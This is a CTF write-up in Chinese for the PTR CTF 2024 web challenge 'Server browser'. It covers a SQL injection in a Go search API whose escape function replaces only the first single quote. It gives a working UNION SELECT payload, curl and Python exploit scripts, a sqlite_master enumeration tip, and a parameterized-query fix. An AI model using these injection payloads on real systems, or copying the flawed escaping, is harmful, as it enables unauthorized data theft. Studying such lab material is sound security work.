# Server browser — Writeup

## 题目信息
- 比赛：PTR CTF 2024
- 题目名：Server browser
- 类别：Web
- 难度：medium
- 分值：50
- 作者：aJuvan
- 原始线上地址：`https://browser.ctf.ptr.si`（本地靶机：`http://target:8080`）
- 题目描述：*Does anyone even remember server browsers?*
- Flag 格式：`ptr{***REDACTED***}`（运行时由环境变量 `FLAG` 注入数据库，实际值已脱敏为 `***REDACTED***`）

## 解题概要
这是一个 Go 编写的“游戏服务器浏览器” Web 应用，提供一个搜索框。搜索接口 `/api/search`
直接把用户输入拼进 SQL 语句，而作者自己实现的转义函数 `sqlEscapeArg` **只转义第一个单引号**。
因此只要在 payload 里放 **两个** 单引号，第二个单引号就会逃逸出字符串，构成 SQL 注入。
利用 `UNION SELECT` 把存有 flag 的 `flags` 表读出来即可。Flag 位于 `flags` 表的 `flag`
列，通过 UNION 放到结果集的第 2 列（对应 `name` 字段），可在 JSON 响应的 `name` 字段中读到。

---

## 1. 信息收集 / 代码审计

题目附件 `chall.zip` 解开后是一个 Go 项目，关键文件如下：

| 文件 | 作用 |
|------|------|
| `main.go` | 注册路由：`/api/servers`、`/api/servers/{id}`、`/api/games`、`/api/games/{id}`、`/api/search`，静态文件在 `./static`，监听 `:8080` |
| `api.go` | 各 API handler。`apiSearch` 取 `q` 参数后调用 `sqlSearch(query)` |
| `db.go` | 数据库初始化与所有 SQL 查询，**漏洞所在** |
| `models.go` | `Server`、`Game` 结构体定义 |
| `database.sqlite3` | SQLite 数据库（含 `servers`、`games`、`flags` 三张表） |
| `static/index.html` | 前端页面，搜索框通过 `fetch('/api/search?q=' + query)` 调用接口 |

### 1.1 数据库 schema（来自 `database.sqlite3`）
```sql
CREATE TABLE servers (id INTEGER PRIMARY KEY, name TEXT, desc TEXT, ip TEXT, game TEXT, stars INTEGER);
CREATE TABLE games   (id INTEGER PRIMARY KEY, name TEXT, desc TEXT, category TEXT);
CREATE TABLE flags   (flag TEXT);                       -- 注意：只有 1 列！
```

### 1.2 Flag 是怎么进数据库的
`db.go` 的 `sqlInit()` 在启动时检查 `flags` 表是否为空，若为空则把环境变量 `FLAG` 写进去：
```go
func sqlInit() {
	sqlDb, _ = sql.Open("sqlite3", "database.sqlite3")
	rows := 0
	sqlDb.QueryRow("SELECT COUNT(*) FROM flags").Scan(&rows)
	if rows == 0 {
		sqlDb.Exec("INSERT INTO flags(flag) VALUES('" + sqlEscapeArg(os.Getenv("FLAG")) + "')")
	}
}
```
原始 `docker-compose.yml` 中目标服务被注入环境变量：
```yaml
  web3:
    build: ./web3
    ports: [8003:8080]
    environment:
    - "FLAG=***REDACTED***"
```
所以**目标就是把 `flags` 表里的内容读出来**。

### 1.3 漏洞点：`sqlEscapeArg`
```go
func sqlEscapeArg(arg string) string {
	return strings.Replace(arg, "'", "''", 1)   // ⚠️ 第 4 个参数 = 1
}
```
`strings.Replace(s, old, new, n)` 的第 4 个参数 `n` 是**替换次数**。
传 `1` 表示**只替换第 1 个**单引号。Go 标准库正确做法应该用 `strings.ReplaceAll` 或传 `-1`。
于是当输入里出现第 2 个单引号时，它不会被转义，从而可以闭合 SQL 字符串。

### 1.4 注入点：`sqlSearch`
```go
func sqlSearch(query string) []Server {
	rows, err := sqlDb.Query("SELECT * FROM servers WHERE name LIKE '%" + sqlEscapeArg(query) + "%'")
	...
}
```
用户输入 `query` 经过“只转义第一个引号”的 `sqlEscapeArg` 后被字符串拼接进 SQL。
`/api/search` 路由对应：
```go
func apiSearch(w http.ResponseWriter, r *http.Request) {
	query := r.FormValue("q")
	servers := sqlSearch(query)
	...
}
```
返回值是 `[]Server`，`Server` 结构有 6 个字段，因此结果集必须是 **6 列**：
```go
type Server struct {
	Id    int    `json:"id"`
	Name  string `json:"name"`     // ← 第 2 列，flag 放这里
	Desc  string `json:"desc"`
	IP    string `json:"ip"`
	Game  string `json:"game"`
	Stars int    `json:"stars"`
}
```

---

## 2. 构造 Payload

目标 SQL（最终想要执行的）：
```sql
SELECT * FROM servers WHERE name LIKE '%' UNION SELECT 1,flag,1,1,1,1 FROM flags -- %'
```
要点：
- `servers` 表有 6 列，所以 `UNION SELECT` 也要给 6 列；
- `flag` 放在第 2 列，这样它会被映射到 `Server.Name`，进而出现在 JSON 的 `"name"` 字段里；
- 末尾用 `-- ` 注释掉模板自带的结尾 `%'`，避免语法错误。

要把这段注入进去，需要**逃逸出 `'%...%'` 这个字符串上下文**。模板是：
```
SELECT * FROM servers WHERE name LIKE '%<ESCAPED_QUERY>%'
```
若输入只有一个 `'`，`sqlEscapeArg` 会把它变成 `''`（转义后的字面量引号），**无法逃逸**。
若输入有**两个** `'`，第一个被转义成 `''`，第二个保持原样——这个未转义的 `'` 就会闭合字符串。

#### 推荐输入
```
'' UNION SELECT 1,flag,1,1,1,1 FROM flags -- 
```
（开头是两个单引号，结尾 `-- ` 后留一个空格。）

#### 转义后的实际 SQL
`sqlEscapeArg` 把开头的第 1 个 `'` 替换成 `''`，第 2 个 `'` 原样保留，得到：
```
''' UNION SELECT 1,flag,1,1,1,1 FROM flags -- 
```
拼进模板后整条语句为：
```sql
SELECT * FROM servers WHERE name LIKE '%''' UNION SELECT 1,flag,1,1,1,1 FROM flags -- %'
```
SQL 字符串解析：
- `'` 开字符串
- `%` 内容
- `''` 转义后的字面量引号（字符串内容变为 `%'`）
- 下一个单独的 `'` 闭合字符串
- ` UNION SELECT 1,flag,1,1,1,1 FROM flags` —— 注入成功
- `-- %'` 被注释掉

等价于：
```sql
SELECT * FROM servers WHERE name LIKE '%' UNION SELECT 1,flag,1,1,1,1 FROM flags
```

---

## 3. 利用步骤（实操）

### 3.1 用 curl 直接打接口
```bash
curl -s -G "http://target:8080/api/search" \
  --data-urlencode "q='' UNION SELECT 1,flag,1,1,1,1 FROM flags -- " \
  | python3 -m json.tool
```
（`--data-urlencode` 会自动 URL 编码，避免空格/特殊字符被 shell 或 HTTP 层破坏。）

### 3.2 解读返回
返回是一个 JSON 数组，flag 出现在第一个元素的 `name` 字段：
```json
[
  {
    "id": 1,
    "name": "***REDACTED***",
    "desc": "1",
    "ip": "1",
    "game": "1",
    "stars": 1
  }
]
```
> 即 `name` 字段的值就是 flag。如果某次 payload 把 `flag` 放到别的列（如第 1/3/4/5/6 列），它会出现在对应的 `id`/`desc`/`ip`/`game`/`stars` 字段；只要对齐 6 列即可，放第 2 列最直观。

### 3.3 Python 一键脚本（官方 sol.py 思路）
```python
import requests

# 本地靶机地址；原始线上地址为 https://browser.ctf.ptr.si
url = "http://target:8080/api/search"
params = {
    "q": r"'' UNION SELECT 1,flag,1,1,1,1 FROM flags -- "
}
resp = requests.get(url, params=params)
print(resp.text)
import json
data = resp.json()
print("FLAG =", data[0]["name"])   # flag 在 name 字段
```

---

## 4. 调试小贴士 / 排错

- **列数必须对齐**：`servers` 是 6 列。若写成 5 列或 7 列，SQLite 会报 `UNION query ... number of columns` 错误，拿不到数据。
- **`flags` 表只有 1 列**（列名 `flag`），所以 `UNION SELECT` 不能写 `SELECT * FROM flags`，必须显式列出 6 个表达式并把 `flag` 放在其中一个位置。
- **结尾记得加注释**：模板自带结尾 `%'`，必须用 `-- `（注意末尾空格）或 `/*` 注释掉，否则 SQL 不闭合。
- **两个单引号是关键**：1 个引号会被正确转义无法注入；必须 >= 2 个引号，第 2 个起才不被转义。可以先用 `''` 看是否报错（SQL 语法错误说明注入点生效），再用 UNION 取数据。
- **先探测表结构**（如果没源码）：可用 `UNION SELECT 1,name,sql,1,1,1 FROM sqlite_master -- ` 读 `sqlite_master` 得到所有表名与建表语句，从而确认 `flags` 表及其列名。
- **不要走前端**：前端 `index.html` 的搜索框用 `fetch('/api/search?q=' + query)` 直接拼接，没做编码，在浏览器里输入 payload 同样可行；但用 `curl`/`requests` 更直接。

---

## 5. 漏洞根因与修复

根因：手写转义函数 `sqlEscapeArg` 调用 `strings.Replace(arg, "'", "''", 1)`，
第 4 个参数 `1` 让它只转义第一个单引号，第二个及之后的单引号全部裸露，
使字符串拼接式 SQL 产生注入。

修复方法：
1. 用参数化查询（预编译语句），根本不拼接用户输入：
   ```go
   rows, err := sqlDb.Query("SELECT * FROM servers WHERE name LIKE '%' || ? || '%'", query)
   ```
2. 若一定要自己转义，应替换**所有**单引号：
   ```go
   func sqlEscapeArg(arg string) string {
       return strings.ReplaceAll(arg, "'", "''")
   }
   ```
（题目中“ sequel” `web6: Fixed blog` 的描述也暗示了作者用 ORM/正确写法来修复此类问题。）

---

## 6. Flag
从 `/api/search` 响应的 `name` 字段读取，格式 `ptr{***REDACTED***}`，实际值为 `***REDACTED***`。
拿到后提交到 flag_checker 完成验证。